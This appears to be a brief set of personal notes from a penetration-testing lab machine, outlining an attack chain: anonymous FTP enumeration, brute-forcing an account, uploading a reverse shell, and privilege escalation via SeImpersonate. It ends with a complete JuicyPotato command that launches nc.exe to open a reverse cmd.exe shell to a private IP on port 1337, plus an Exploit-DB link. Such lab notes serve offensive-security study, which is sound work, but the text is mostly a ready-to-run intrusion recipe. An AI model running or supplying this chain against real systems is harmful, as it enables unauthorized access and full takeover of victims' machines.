anon ftp, go inside and enum
find account name and bruteforce
after bruteforce success , go enum find creds for port 80 page. upload rev shell via ftp and run .

privesc - seimp
https://www.exploit-db.com/exploits/15589

Juicy.Potato.x86.exe -t * -p c:\windows\system32\cmd.exe -a "/c C:\Users\apache\Desktop\nc.exe 192.168.45.245 1337 -e cmd.exe" -l 1337 -c "{3c6859ce-230b-48a4-be6c-932c0c202048}"